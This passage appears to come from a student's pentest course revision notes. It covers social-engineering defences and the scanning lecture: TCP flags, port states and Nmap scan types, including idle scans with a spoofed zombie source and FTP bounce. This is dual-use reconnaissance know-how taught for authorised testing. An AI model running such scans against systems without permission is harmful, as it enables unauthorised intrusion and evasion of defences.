| **Plain lookalike domain** | A real-looking name such as `company-helpdesk.com`. **Scattered Spider registered names like `targetsname-helpdesk[.]com`** |
| **URL shortener** | A link made much shorter **still redirects to the target page**, so the **real destination is hidden** |
| **QR code** | **The destination is not visible before scanning**, and small phone screens constrain what is displayed |

⭐ **Browsers help with punycode and lookalike warnings, but the safe habit is to CHECK THE REAL DOMAIN in the address bar rather than trusting how the page looks.**

### 5.21 ⭐ Social engineering defences

| Defence | Detail |
|---|---|
| **Policy and awareness training** | **A written policy lets an employee REFUSE a request**, and training makes the staff use it. *Policy alone is ineffective unless taught and reinforced* |
| **Call-back verification** | **For resets and payments, verify through a SEPARATE channel and contact the company directly** |
| **Blame-free reporting** | **An easy way to report a suspicious message**, because **fear stops people reporting** |
| **Phishing-resistant MFA** | **FIDO2/WebAuthn is the gold standard**; **number matching** is the interim fix for push fatigue. **NOT susceptible to push bombing or SIM swap**; CSA ranks FIDO2 as **the strongest option** |
| **DMARC set to reject** | Builds on **SPF and DKIM**, so **spoofed mail from your domain is blocked**. Policies = **none, quarantine, reject**; **CISA recommends reject** |
| **Filtering** | **DNS and URL denylists**, and **macros blocked by default** |
| **ScamShield and 1799** | The **Singapore app blocks reported scam numbers** and lets users check/report; *"**When in doubt, call 1799**"* |

> ⭐ **Process beats persuasion: a rule the help desk can point to ends the argument with a caller.**
> ⭐ **NCSC suggests measuring how many people REPORTED a phish, not how many CLICKED.**

> **Quick check:** which human-based technique would a **help-desk call-back rule** stop? → **Posing as an employee to the help desk**, and **claiming third-party authorisation**. The help desk **hangs up and calls back on a number from the company directory**, so the caller has to be who they claim. **A call-back rule does NOT stop shoulder surfing or dumpster diving — no call involved.**

### 5.22 Social engineering inside a pentest

| Rule | Detail |
|---|---|
| **Opt-in scope** | **PTES asks which email addresses and phone numbers may be targeted**, whether **physical-access pretexts are approved**, and **how many people** |
| **Signed first** | **Testing doesn't start until the permission-to-test document is signed** (NIST) |
| **No naming and shaming** | Results **"improve security and not to single out individuals"** |

⭐ **Report PROCESS weaknesses — such as a help desk with no call-back rule — NOT the people who fell for it.**
**Social engineering is normally OUTSIDE a standard network pentest** (L02), and **this module has no social engineering lab**.

> **True or false: "A pentest report should name the employees who clicked the phishing link." → FALSE.** Report the **process weakness** (missing call-back rule, no easy way to report) and **give the counts without names**.

### 5.23 L05 summary table

| Phase | Tools | What you get | Needs |
|---|---|---|---|
| **Passive** | Public records, WHOIS/RDAP, IP registries, search engines, CT logs, DNS lookups | People, providers, domains, address ranges, subdomain names | **Nothing — the target never sees it** |
| **Active** | ping, traceroute, nmap, ARP discovery (netdiscover, arp-scan), DNS/SMB/SNMP/SMTP enumeration | Live hosts, paths, open ports, services, **users, shares** | **Written authorisation — it shows in their logs** |
| **Social engineering** | Impersonation, help-desk calls, shoulder surfing, dumpster diving; attachments, phishing, push bombing, BEC, lookalike links | **Credentials, access, payments** | **Explicit approval of who may be targeted**; defended by call-back rules, phishing-resistant MFA and DMARC |

**Every phase feeds the next.** In L06 the hosts and services you mapped **become targets for vulnerability identification**.

### 5.24 Week 5 THM rooms — what they drill

| Room | Core skills |
|---|---|
| **Dig Dug** | **DNS only** — a `dig` challenge. Zone transfers, TXT records, subdomain discovery; the hint is literally "dig". Reinforces **`dig axfr`**, record types and reading `dig` output |
| **Active Reconnaissance** | **ping**, **traceroute**, **telnet** (banner/banner grab on port 23), **web browser** as a recon tool, **`curl`/`wget`**, `nmap -sn`, port scan |
| **Nmap Live Host Discovery** | **`-sn`**, ARP scan on the LAN, ICMP echo/timestamp/address-mask, TCP SYN/ACK ping, `-Pn`, `-sL`, scanning a whole subnet |
| **Nmap Basic Port Scans** | **`-sT` vs `-sS` vs `-sU`**, `-F` (top 100), `-p` ranges and lists, **port states**, `--top-ports`, `-r` (don't randomise order) |
| **Nmap Advanced Port Scans** | **`-sN`, `-sF`, `-sX`, `-sM`, `-sA`, `-sW`, `-sI`**, `--spoof-mac`, when each fails |
| **Nmap Post Port Scans** | **`-sV`** service/version detection, **`-O`** OS detection, `--osscan-guess`, **`-A`**, **`-sC` / `--script`**, NSE categories, output formats **`-oN`/`-oX`/`-oG`/`-oA`**, timing **`-T0`–`-T5`** |

---

## 6. WEEK 6 — VULNERABILITY IDENTIFICATION 1 (L06)

### 6.1 Where this fits

```
IDENTIFICATION MAP
  Network mapping  →  Port scanning  →  OS fingerprinting  →  Version scanning  →  Vulnerability scanning
  (done in L04)       (Parts 2–5)        (Part 5)              (Part 5)             (Part 6 / L08)
```
- **L04 already found the live hosts and mapped the network** → **this lecture starts at the port**.
- Follows the same order as **NIST's three technical steps**: **network discovery → port and service identification → vulnerability scanning**.
- **Part 4 (stealth & IDS evasion), banner grabbing, fingerprinting + NSE, vulnerability scanning** continue in **L08**.
- **War dialing is a legacy branch, covered for history only.**

### 6.2 What scanning is
- **Interacts with the target** — scanning **sends probes** to the target's own systems and **reads how they answer**, which **goes beyond reading public records**.
- **Learns about hosts and networks** — what is **alive**, what **listens**, what **runs**.
- ⭐ **NIST separates two jobs:** port scanners *"identify active hosts, operating systems, ports, services, and applications,"* but they **"do NOT identify vulnerabilities."** → **Scanning gives the FACTS; a later step JUDGES them.**
- **Every probe touches the target**, so the **written authorisation and CMA limits from L04 apply to each scan**.
- **What the scan finds decides which exploit is worth trying later** (L09).

### 6.3 ⭐ The six-stage scanning workflow

| Stage | Input ← Output |
|---|---|
| **1. Network sweeping** | → **Live hosts** (done in L04) |
| **2. Network tracing** | → **Network map** (done in L04) |
| **3. Port scanning** | Live hosts → **Open ports** (Parts 2–4) |
| **4. OS fingerprinting** | Open ports → **OS guess** (Part 5) |
| **5. Version scanning** | Open ports → **Service names and versions** (Part 5) |
| **6. Vulnerability scanning** | Versions → **Known weaknesses** (Part 6) |

⭐ **Each stage takes the previous stage's result as its input.** The live-host list tells the port scan **where to probe**; the open ports tell fingerprinting and version scanning **what to question**; the **service versions are what the vulnerability scan compares against known weaknesses**.

### 6.4 Types of scanning

| Type | What it does | What you get | Taught in |
|---|---|---|---|
| **Network sweeping** | Sends probe packets to **every address** in the target range | **The list of live hosts** | L04 |
| **Network tracing** | Works out the **topology** of the target network and draws a map from the **TTL results** | **A network map** | L04 |
| **Port scanning** | Looks for **listening TCP and UDP ports**; the port number **hints at the service** | **Open ports on each host** | Parts 2–4 |
| **OS fingerprinting** | Works out the **operating system from network behaviour**, by **specially crafted test packets** or by **sniffing the target's traffic** | **An OS guess** | Part 5 |
| **Version scanning** | **Talks to open TCP and UDP ports** to learn the **service and its version** — an admin may run a service on an **alternative port** | **Service names and versions** | Part 5 |
| **Vulnerability scanning** | **Compares the findings with known weaknesses** | **A list of potential vulnerabilities** | Part 6 |

> ⭐ **Sweeping and tracing answer WHERE the hosts are. Port scanning answers WHAT each host offers** — a host that is up tells you **nothing yet** about its services.
> **Interpretation matters:** NIST notes that with port scanners *"the scanning process is highly automated but **interpretation of the scanned data is not**."*

### 6.5 ⭐ Scan the IP, NOT the name

| Problem | Detail |
|---|---|
| **One name, many machines** | Many networks use **DNS to spread load**, so **a single name can return several addresses** |
| **The blend** | **Probes sent to the name can land on different machines**, and the results **blend as if one host answered** |
| **Nmap's behaviour** | When a name resolves to more than one address, **only the FIRST is scanned** unless the tester asks for all of them |
| **The risk** | **A later scan of the same name can reach a different machine**, so **results from two runs may not match** |
| **The expected service may not exist** | A service seen on one machine **may be missing** from the machine you later test |

⭐ **Fix:** **Resolve the name ONCE, list EVERY address it returns, and scan the addresses the client has put in scope.**

### 6.6 ⭐ Large scans — four ways to cut the load (each has a cost)

| Strategy | What you do | What it fixes | What it costs |
|---|---|---|---|
| **Sample HOSTS** | Pick **sample targets whose configuration looks like the others**; **scan the sample only** and treat findings as a guide | NIST: scanning **a small sample can be much more efficient and nearly as effective**, especially **managed, similarly configured** hosts | **The sample may mislead** — a flaw unique to an untested host is **missed**. Suits a **lab built from one image**; suits a **mixed network of hand-built servers poorly** |
| **Sample PORTS** | **Scan the interesting ports** (21 FTP, 22 SSH, 25 SMTP, 80 HTTP); use the **IANA registry** | Faster; Nmap's **default top 1,000 catches ~93% of TCP and 49% of UDP**; **top 100 reaches 78% of TCP** | **The rest stay untested** — any of them may be vulnerable. **The gap is worst for UDP** and for services moved to unusual ports |
| **Check the RULESET** | **Review the network firewall ruleset and scan only the ports the firewall does not protect** | **Removes the sampling weakness** — **every reachable port** is covered | **Needs effort from the client's staff**, and **the test is no longer black box** (it moves toward **grey/white box**). **Does NOT test the firewall itself** |
| **Hyper-fast** | **Scan from many machines** · **raise parallelism** · **lower timeouts** · **use a fast scanner (masscan)** | **Speed** | **Risk of DoS**: masscan can scan the internet in **under 5 minutes at 10 million packets/sec**, its **default is only 100 pps**, and *"networks often crash under the load masscan can generate."* **NIST warns customised packets can trigger DoS → send in low-traffic periods.** ⭐ **Raise the rate ONLY with the client's WRITTEN approval and an agreed test window** |

### 6.7 ⭐ Verify with a sniffer
- **Run a sniffer ALONGSIDE the scan**, capturing traffic on **the tester's machine for the whole length of the scan**.
- **Confirm the packets** — that probes **leave** the machine and replies **come back**, so the scan is doing what you believe.
- ⭐ **A scanner reports what it CONCLUDED; the capture shows what was ON THE WIRE.** When they disagree (e.g. no replies at all), the fault may lie in **the tester's own network path, not in the target**.
- **Choose a small tool: `tcpdump`** — small, flexible and fast. NIST adds that a sniffer **can do name lookups of its own, which generate extra traffic**.

```bash
tcpdump -i eth0 -n host 192.168.1.10
tcpdump -i eth0 -n port 445 -w scan.pcap
```

### 6.8 Scanning tool categories

| Category | What it is | What it finds | Examples |
|---|---|---|---|
| **War dialers** | Dials a **predefined range of phone numbers** and reports what answers, to find **open modems** | Badly secured external dial-in connections | THC-Scan, PhoneSweep, TeleSweep |
| **War driving** | Driving around looking for wireless | **Wireless access points** | **Kismet** (sniffer + wireless IDS + wardriving tool) |
| **Network mappers** | Discover hosts and layout | **Live hosts and network layout** | **Ping sweeps, traceroute, Maltego** |
| **Port scanners** | Probe ports | **Open ports** | **Nmap, Zenmap** |
| **Vulnerability scanners** | Compare against known weaknesses | **Misconfigurations, unpatched systems, known weaknesses** | **Nessus** |

### 6.9 War dialing (legacy, but examinable as history)

| Aspect | Detail |
|---|---|
| **Why it worked** | **Backup lines** — many servers kept **a modem and phone line** in case the primary Internet link failed. **Weakly controlled dial-in ports** — companies controlled them **less strictly than the firewall**. **Passwords in the clear** — many used **PAP (Password Authentication Protocol)**, which sends the password **"in the clear"**, with **no protection from repeated guessing** |
| **The core insight** | ⭐ **The firewall guards ONE path (IP traffic) and NOTHING else. A modem is a SECOND path — a door that bypasses every IP control.** *"One million dollars in firewalls and security can be defeated by one cheap modem."* (Sandstorm Enterprises, maker of PhoneSweep — **marketing**, but the technical point holds) |
| **The risk follows the host** | An **unconnected PC risks ONE machine**; **a modem on a networked machine exposes the WHOLE network** |
| **Steps** | **1 Identify the line** → **2 Nudge and log in** → **3 Guess passwords** |
| **Free tools** | **THC-Scan, ToneLoc** — DOS-era | 
| **Commercial** | **PhoneSweep (1998, the first commercial war dialer), TeleSweep** — sold to companies to **test their own lines** |
| **What a dialer does** | Calls each number **repeatedly to tell a fax from a data modem**, records **carriers, tones and voice mailboxes**; sends **nudging sequences** to recognise remote-access software, checks whether a password is needed, logs in with the **matching client** |
| **Password guessing** | Tries **default or custom lists** — the **THC-LoginHacker** add-on did this for THC-Scan. **PhoneSweep identified over 300 system types** → **once the system type is known, an administrator name is more likely to work on Windows than `root`** |
| **Today** | **Cellular and dial-up links**: vendors still reach field equipment via **cellular modems, 4G/5G, dial-up and dedicated lines**. **Controllers on the Internet**: SCADA devices/HMIs **findable through Shodan for over a decade**. **VoIP**: **SIPVicious** finds **SIP servers, identifies working extensions and cracks digest passwords**. *A controller with **no authentication** can be altered by a remote attacker **even without a vulnerability*** |
| **Defence** | **Disconnect Internet-accessible OT devices unless built for it**, and put required remote access **behind a firewall with MFA and logging** |

> **The idea of probing a range to find a forgotten way in has moved FROM PHONE NUMBERS TO IP ADDRESSES AND EXTENSIONS.**

> **Quick check:** a client asks you to scan **4,000 hosts over one weekend** and says their shop is at **one name that returns six addresses**. **Two decisions first?**
> (1) **Resolve the name and scan the six addresses that are in scope** — scanning the name can blend results from several machines.
> (2) **Cut the load** — **sample hosts** (cost: the sample may not represent the rest) or **sample ports** (cost: untested ports may be vulnerable). **A ruleset review avoids both costs but loses the black-box view.** **Raise the scan speed only with approval**, because fast scans can crash networks, and **run a sniffer to confirm the scan is working**.

### 6.10 PART 2 — Ports, TCP and UDP

**Port scanning objectives**
1. **Verify the system exists** — **any reply to a probe proves a live host** sits at that address.
2. **Find ports that accept connections** — a sweep says **up or down**; a port scan says **which services the host offers**.
3. **Name the service** — the port number **hints** at the service behind it.

⭐ **A ping sweep finds HOSTS. A port scan finds WHAT EACH HOST OFFERS.**
A **bare scan with no options checks 1,000 TCP ports**.

### 6.11 ⭐ Port ranges

| Range | Name | Who assigns it |
|---|---|---|
| **0–1023** | **System (well-known) ports** | **IANA**, through **IETF Review or IESG Approval** |
| **1024–49151** | **User ports** | IANA, through IETF Review, IESG Approval or **Expert Review** |
| **49152–65535** | **Dynamic / private ports** | **Not assigned: any program may pick one** |

- The **IANA registry** records each entry as a **service name, a port number and a transport protocol (TCP or UDP)**.
- ⭐ **It is a CONVENTION, not a guarantee: an administrator can run any service on any port.**
- **A port is open when a program LISTENS on it** → **an open port is a SERVICE the tester can examine, not just a number.**

### 6.12 ⭐ TCP flags — all EIGHT (RFC 9293)

Every TCP segment header carries a set of **one-bit control bits** — RFC 9293 assigns **eight**.

| Flag | Name | Meaning |
|---|---|---|
| **SYN** | Synchronize | **Open a connection** and **offer a starting sequence number** |
| **ACK** | Acknowledgment | The **acknowledgment field is significant**: the sender **confirms data or a connection step** it received |
| **FIN** | Finish | **No more data** from the sender: one side announces **it finished sending** |
| **RST** | Reset | **Refuse or abort** a connection **immediately** |
| **URG** | Urgent | The **urgent pointer field is significant**: part of the data is marked urgent |
| **PSH** | Push | **Deliver the data without waiting** to fill a buffer |
| **CWR** | Congestion Window Reduced | The sender **tells the peer it has slowed down** after a congestion signal |
| **ECE** | ECN-Echo | The receiver **reports that the network marked traffic as congested** |

- **URG/PSH shape how data is handed over; CWR/ECE belong to ECN** (explicit congestion notification), which lets a router **mark** traffic as congested **instead of dropping it**.
- ⭐ **A connection works without any of those four, so a NORMAL handshake NEVER sets them.** A segment that sets **odd combinations** is a **deliberate signal**, and **some scan techniques depend on that**.

### 6.13 ⭐ Three-way handshake

```
CLIENT                              SERVER
1. SYN, sequence number 100   →
                               ←    2. SYN-ACK, acknowledges 101
3. ACK: the client confirms   →      (connection established)
```
Only after the third segment can data flow. ⭐ **A port scanner reads the SECOND segment: a server answers a SYN with SYN-ACK ONLY when a program listens on that port.**

**Closing a connection and RST**
```
1. FIN  →  2. ACK  →  3. FIN  →  4. ACK and wait
```
Each direction is **shut separately**; the side that closed first stays in **TIME-WAIT** for **twice the maximum segment lifetime (2×MSL)**.
**RST is the opposite: it ABORTS the connection at once, with no further exchange.** ⭐ **A reset is valid only if its sequence number falls inside the window the receiver expects** — which makes a **blind reset harder to forge**.

### 6.14 ⭐⭐ The closed-port RST rule (this is the key to FIN/NULL/XMAS)

| State | Behaviour |
|---|---|
| **CLOSED port** | **Answers ANY segment with a RST, except a segment that is itself a reset** |
| **LISTENING (open) port** | **Ignores an incoming RST**, answers a **stray ACK with a reset**, answers a **SYN with SYN-ACK**, and **drops any other segment without a reply** |

**RST construction:**
- **ACK bit OFF** → the reset uses **sequence number ZERO** and **acknowledges the incoming sequence number + the segment length**.
- **ACK bit ON** → the reset takes its **sequence number from the incoming acknowledgment field**.

⭐ **So a CLOSED port answers with RST, while an OPEN port stays SILENT for a segment that carries no SYN, ACK or RST.** **The FIN, NULL and XMAS scans read exactly this difference.**

### 6.15 ⭐ Replies: open, closed, filtered

| Probe | Open port | Closed port | Filtered |
|---|---|---|---|
| **SYN** | **SYN-ACK** | **RST** | **No reply after retries**, or **ICMP unreachable** |

- **SYN-ACK means OPEN. RST means CLOSED.**
- ⭐ **Either answer proves the host is UP and that NO firewall hid the port.** A closed port still tells the tester something.
- **Filtered** = a **packet filter stopped the probe before it reached the port**. Two replies mark it:
  - The filter **drops the probe silently** → scanner hears **nothing even after retransmissions**;
  - Or the filter returns **ICMP destination unreachable — type 3 with code 1, 2, 3, 9, 10 or 13**.
- ⭐ **FILTERED MEANS UNKNOWN, NOT SAFE — the firewall hid the answer.**

### 6.16 ⭐⭐ Six port states (memorise)

| State | What Nmap concluded | What it means for the tester | Typical cause |
|---|---|---|---|
| **open** | An application is **actively accepting** TCP connections, UDP datagrams or SCTP associations | **A live service to examine and fingerprint** | — |
| **closed** | The port is **accessible and answers probes, but no application is listening** | The host is up; nothing here | — |
| **filtered** | **Packet filtering prevents the probes from reaching the port**, so Nmap **cannot tell if it is open** | **Something blocks the path** — a firewall or router rule | No reply / ICMP unreachable |
| **unfiltered** | The port is **accessible, but Nmap cannot determine open or closed** | A **reply, such as a RST, that does not separate the two** | **ACK scan** result |
| **open\|filtered** | Nmap **cannot determine whether open or filtered** | **No reply, which an OPEN port or a FILTER can both cause** | **FIN/NULL/XMAS/UDP** results |
| **closed\|filtered** | Nmap **cannot determine whether closed or filtered** | **Replies that fit BOTH a closed port and a filter** | — |

⭐ **These states record HONEST UNCERTAINTY.**
- A scan that **can only observe silence** (FIN, NULL, XMAS) **cannot separate open from filtered** → reports **open|filtered**.
- A scan that **maps firewall rules** (ACK) **reaches the unfiltered state**.
- **Reading them correctly stops a tester reporting a port as open when the scan never proved it.**
- ⭐ **An uncertain state IS a result. Follow it up with a DIFFERENT scan type.**

### 6.17 UDP basics

| Property | Detail |
|---|---|
| **Connectionless** | **UDP has no handshake**: a program just **sends a datagram to a port and hopes it arrives** |
| **No delivery guarantee** | **RFC 768** says **delivery and duplicate protection are not guaranteed**, so **a missing reply proves little** |
| **Few options to vary** | UDP has **no control bits like TCP**, so a scanner has **fewer ways to build a probe** |
| **How you read a UDP scan** | A **reply from the service = open**; an **ICMP port unreachable = closed**; **silence is ambiguous** |
| **Why it's slow** | Many hosts **limit how fast they send ICMP errors** |
| **Why it still matters** | **UDP carries DNS and SNMP** (enumerated in L05) → **skipping UDP leaves real services unseen** |

### 6.18 PART 3 — Choosing a scan type

| Group | Scans | Idea |
|---|---|---|
| **Full handshake scans** | **Connect (`-sT`)** | Finishes the handshake **through the operating system**, needs **no special privileges** |
| **Half-open scans** | **SYN (`-sS`)** | Builds **its own packets** and **never completes the handshake** → the usual default |
| **Odd-flag scans** | **FIN, XMAS, NULL, ACK, Window, Idle** | Send **unusual packets** to **slip past filters** or to **map a firewall** |
| **Other protocols** | **UDP (`-sU`)**, **IP protocol (`-sO`)** | Reach services and protocols TCP scans never see |

⭐ **No scan type is best.** **Privileges, the firewall in the path and the question being asked decide which one to run.**
Every technique sends **a probe** and reads **the reply**; they differ in **the probe**, **the replies it provokes**, and **what each reply proves**.

### 6.19 ⭐⭐ The eight TCP scan types (highest-yield table in the paper)

| Scan | Flag | Probe sent | Closed port answers | Open port answers | What it reports | Main limit |
|---|---|---|---|---|---|---|
| **Connect** | `-sT` | **Full TCP connect** via the OS | **RST** | **SYN-ACK → ACK** (handshake completes) | **open, closed, filtered** | **Slower**, and **more likely to be logged** |
| **SYN (half-open)** | `-sS` | **SYN** | **RST** | **SYN-ACK** | **open, closed, filtered** | **Needs raw-packet rights**; an **IDS can detect it** |
| **FIN** | `-sF` | **FIN only** | **RST** | **No reply** | **closed, filtered, or open\|filtered** | **Windows, many Cisco devices and IBM OS/400 reset EVERY port** |
| **XMAS** | `-sX` | **FIN + PSH + URG** ("lit up like a Christmas tree") | **RST** | **No reply** | same as FIN | same as FIN |
| **NULL** | `-sN` | **NO flags at all** | **RST** | **No reply** | same as FIN | same as FIN |
| **ACK** | `-sA` | **Bare ACK** | **RST** | **RST** | **unfiltered or filtered** | ⭐ **NEVER finds an open port** |
| **Window** | `-sW` | **Bare ACK** (same probe as ACK) | **RST with window size 0 → closed** | **RST with window > 0 → open** | open, closed, filtered | **Depends on a quirk in a MINORITY of systems** → most show **every port closed** |
| **Idle** | `-sI` | **SYN sent with the ZOMBIE's source address** | — | **IPID +2** | **open ports as seen from the zombie** | **Needs an idle zombie**; slow (minutes vs seconds); **closed and filtered look alike** |

**The reverse for connect/SYN:**
- **Connect:** open = **5 packets** (SYN, SYN-ACK, ACK, then RST to tear down); closed = **2 packets**. The **service sees a completed connection** and may **write a log line**; **an IDS will usually detect it**.
- **SYN:** open = **3 packets**; closed = **2**; filtered = **silent**. ⭐ **The application behind an open port never sees a completed connection, so many services log nothing. That is NOT invisibility — Nmap warns that IDSs and personal firewalls CAN detect a SYN scan.**

### 6.20 ⭐ FIN / XMAS / NULL — how they work and how they fail

**The rule they exploit:** ⭐ **a closed port answers ANY segment that lacks a reset with a RST, and an open port DROPS the odd segment silently.**

| Flags in the probe | Closed port | Open or filtered port |
|---|---|---|
| **FIN** | **RST** | **No reply** |
| **FIN, PSH, URG** (XMAS) | **RST** | **No reply** |
| **None** (NULL) | **RST** | **No reply** |

- **None of the three sets SYN, RST or ACK** → they differ only in **which other flags they send**.
- **An ICMP unreachable error marks the port filtered.**
- ⭐ **Because an open port AND a firewall that drops the probe BOTH stay silent, the scanner can only report open|filtered.** **SILENCE IS THE OPEN SIGNAL**, so these scans **cannot tell open from filtered**.

**Two ways they fail:**
| Failure | Detail |
|---|---|
| **Slips past simple filters** | A **non-stateful firewall that only blocks SYN-without-ACK packets** lets these probes through, **since the SYN bit is cleared** |
| **Fails on stacks that reset everything** | **Windows, many Cisco devices and IBM OS/400 send a RST to EVERY probe**, so **every port looks CLOSED** |

⭐ **The scans are trustworthy only against RFC-COMPLIANT systems — in practice most UNIX-based ones. On a Windows target these scans report EVERY PORT CLOSED — that is the STACK's behaviour, NOT proof that nothing is listening.**

> ⭐⭐ **Quick check (classic):** a **FIN scan** shows **every port closed**, but a **SYN scan** of the same server shows **135 and 445 open**. Why the disagreement, and which do you trust?
> **The target is probably a WINDOWS server.** Windows **sends a RST to every FIN probe whatever the port's state**, so the FIN scan shows all closed. **The SYN scan reads the standard handshake, which every compliant stack answers correctly → TRUST THE SYN SCAN.** Same applies to **XMAS and NULL**.

### 6.21 ⭐ ACK scan — maps the FIREWALL, not the host

| Reply | Meaning |
|---|---|
| **RST** | ⭐ **UNFILTERED** — the probe **reached the port**, and **BOTH open and closed ports reset an ACK they did not expect** |
| **No reply after retransmissions**, or **certain ICMP unreachable errors** | ⭐ **FILTERED** — **a firewall is blocking that port** |

- An **ACK for a connection that does not exist is UNEXPECTED**.
- ⭐ **A STATEFUL firewall DROPS it**, because **its connection table has no matching entry**; a **STATELESS filter PASSES it**.
- **The scan therefore shows whether a firewall is STATEFUL and which ports it FILTERS** — Nmap calls this **one of the most interesting uses of the technique**.
- ⭐ **It NEVER reports a port as open, or even open|filtered** — **run it to learn the ruleset, then use another scan to find what is open behind it.**
- Nmap notes **different scan types do not always agree on the same port** → **combine ACK with a second technique, such as FIN, to narrow the results.**

### 6.22 Window and Idle scans (the exotic pair)

**Window scan**
- **The SAME probe as the ACK scan** (a **bare ACK**); **only the way the reply is read is different**.
- The **window field** tells the sender **how much data the receiver will accept**.
- **RST with window size > 0 → OPEN** · **RST with window size 0 → CLOSED**.
- ⚠️ **Some systems show the REVERSE pattern**, so a **mostly-open result with a few closed ports may point at the REAL open ones**. **Treat a window result as a HINT and cross-check it with another scan.**
- **Only a minority of systems set the window this way → most show every port as closed.**

**Idle scan**
- **A ZOMBIE does the talking.** The target sees a **SYN from the ZOMBIE**, so **the scanner's own address never reaches it** and **an IDS tends to blame the zombie**.
- **Uses the IP ID as a side channel:** many systems **raise the IP identification number with every packet they send**, so **probing before and after counts the zombie's packets**.
- **The zombie must be IDLE and use an INCREMENTAL sequence (not one per destination).**
- **Reading the IPID:**
```
1. SYN-ACK probe to the zombie → its IPID = 1308
2. SYN to the target, source forged as the zombie
3. If open, the target sends SYN-ACK to the zombie → the zombie answers RST (1 packet)
4. Probe the zombie again: 1309 = closed, 1310 = open
```
⭐ **Plus ONE = closed or filtered. Plus TWO = open. A BIGGER jump = a zombie that is not idle.**
- **Results show open ports from the ZOMBIE's point of view**, which **can expose TRUST RELATIONSHIPS**: a database that accepts connections **only from a web server** looks **closed to a direct scan** but **open when the web server is the zombie**.
- **Solaris and others keep a SEPARATE IP ID sequence per destination, which breaks the method.**
- ⚠️ **Use only a zombie you have permission to use, because it TAKES THE BLAME.**

### 6.23 UDP scan — reading the replies

| What comes back | State reported | What it means |
|---|---|---|
| **UDP reply from the port** | **open** | A service answered — **rare for an empty probe**, so Nmap sends **protocol-specific requests** to common ports |
| **ICMP port unreachable (type 3, code 3)** | **closed** | **The host's stack states that nothing listens on the port** |
| **Other ICMP unreachable errors (type 3, codes 1, 2, 9, 10 or 13)** | **filtered** | **Another device is refusing the probe** |
| **Nothing, even after retransmissions** | **open or filtered** | **The probe or the service stayed silent, so Nmap cannot decide** |

- ⭐ **CLOSED is the ONLY state the HOST ITSELF announces. Only an ICMP port unreachable error proves a UDP port is closed.**
- **Nmap has reported silent UDP ports as open|filtered since version 3.70 (2004)**, once filtering became common.
- **Silence has THREE common causes:** a **firewall dropped** the probe, the **service ignored a packet that lacked the payload it expected**, or the **packet was lost**.

**Why UDP scans are SLOW:**
| Cause | Detail |
|---|---|
| **Silence forces waiting** | **Open and filtered ports send nothing**, so the scanner **must wait for a timeout and then retransmit** |
| **ICMP errors are RATE LIMITED** | Many hosts **cap them**; **Linux and Solaris are strict** — **one test kernel sent ONE error per second** |
| **The arithmetic is brutal** | At **one error per second**, scanning **all 65,536 ports takes OVER 18 HOURS** |
| **What Nmap does** | **Detects the rate limiting and SLOWS TO MATCH IT** → accurate but slower |
| **Mitigation** | **Scan the most popular ports first** to shorten the wait; **version detection helps** — service-specific probes **turn open\|filtered into open when the service answers** |

⭐ **Scan UDP DELIBERATELY and EARLY, because a full scan can take HOURS.** **Auditors often skip it while attackers use it** — DNS and SNMP run over UDP.

### 6.24 IP protocol scan and FTP bounce

| Scan | Flag | What it does | Reading the replies | Limit |
|---|---|---|---|---|
| **IP protocol scan** | `-sO` | **Asks which IP PROTOCOLS a host supports** (TCP, UDP, ICMP, IGMP) by **probing protocol NUMBERS, not ports**. **By default checks all 256 protocol numbers** | **Any reply → protocol open**; **ICMP unreachable → closed**; **silence → open\|filtered** | ⭐ **NOT a port scan**; rate-limited errors slow it |
| **FTP bounce** | `-b` | **Asks a third-party FTP server that allows proxy connections to connect to the target**, and its **error messages reveal open ports** | Ports opened by a third-party FTP server | **Rarely works — servers stopped proxying**; ⚠️ **bouncing off someone else's FTP server abuses that server → needs the owner's permission** |

⭐ **An END HOST exposes few IP protocols, whereas ROUTERS, FIREWALLS and VPN GATEWAYS show routing or encryption protocols → the results HINT AT A DEVICE'S ROLE.**

### 6.25 ⭐ Choosing a scan — the decision table

| Situation | Scan to run | Why it fits |
|---|---|---|
| **No raw-packet rights** | **Connect (`-sT`)** | Works **through the operating system**, so **any user can run it** |
| **A fast, reliable survey** | **SYN (`-sS`)** | **Quick, clear, works on any compliant stack** |
| **Mapping a FIREWALL** | **ACK (`-sA`)** | Its replies **show which ports are filtered and whether the firewall is stateful** |
| **A Unix-like host behind a SYN-blocking filter** | **FIN, XMAS or NULL** | The **probes carry no SYN flag**, so a **simple filter may pass them** |
| **UDP services** | **UDP (`-sU`)** | **The only technique that sees them**, at the cost of time |

⭐ **Testers COMBINE techniques: SYN finds what is open, ACK explains what the firewall filters, and UDP covers the other protocol. START WITH SYN. Add the others to answer a SPECIFIC question.**

### 6.26 Reading Nmap output

```
nmap scanme.nmap.org (45.33.32.156)     ← report line: name+address scanned, and the reply that proved it alive, with RTT
Host is up (0.24s latency).
Not shown: ...                          ← other addresses not scanned (multi-A name)
PORT      STATE     SERVICE   REASON
22/tcp    open      ssh       syn-ack
80/tcp    open      http      syn-ack
25/tcp    filtered  smtp      no-response
9929/tcp  filtered  npipe     no-response
31337/tcp filtered  Elite     no-response
Nmap done: 1 IP address (1 host up) scanned in ... seconds
```

| Part | What it tells you |
|---|---|
| **Report line** | The name and address scanned, **and the reply that proved it is alive**, with its **round-trip time** |
| **"Other addresses"** | The name **also has an IPv6/other address that this scan did not test** |
| **Column** | **One row per port: number and protocol, STATE, the service usually found there, and the REASON for the state** |
| **Reason `syn-ack`** | The target **answered the SYN with a SYN-ACK** → **open** |
| **Reason `no-response`** | **A firewall dropped the probe** → **filtered** |
| **Final line** | **How many hosts up, and how long the scan took** |

⭐ **The finding in this capture is: TWO services to examine (`ssh`, `http`) plus a firewall that DROPS probes SILENTLY.** (This scan ran **without raw-packet privileges**, so Nmap used the **connect** technique; a privileged SYN scan prints **the same table**.)

### 6.27 L06 recap line
**Types of scanning** + the **six-stage workflow** + **scanning by IP** (not name) + **four ways to cut a large scan** + **sniffer check**.
**Ports:** objectives, **TCP flags**, **handshake**, **RST**, **six port states**, **UDP basics**.
**Scans:** **connect, SYN, FIN/XMAS/NULL, ACK, Window, Idle, UDP, IP protocol, FTP bounce** — **one technique per question**, and how to read each result.

---

## 7. WEEK 6 THM ROOMS — the practical side

### 7.1 Nmap (the room revisit)
Utility room that re-drills: **host discovery, port scanning, service/version, OS detection, NSE scripts, output formats**. If a question asks "which flag", this room is the source.

### 7.2 Network Services (SMB, Telnet, FTP)

| Service | Port | What you do | Key concepts |
|---|---|---|---|
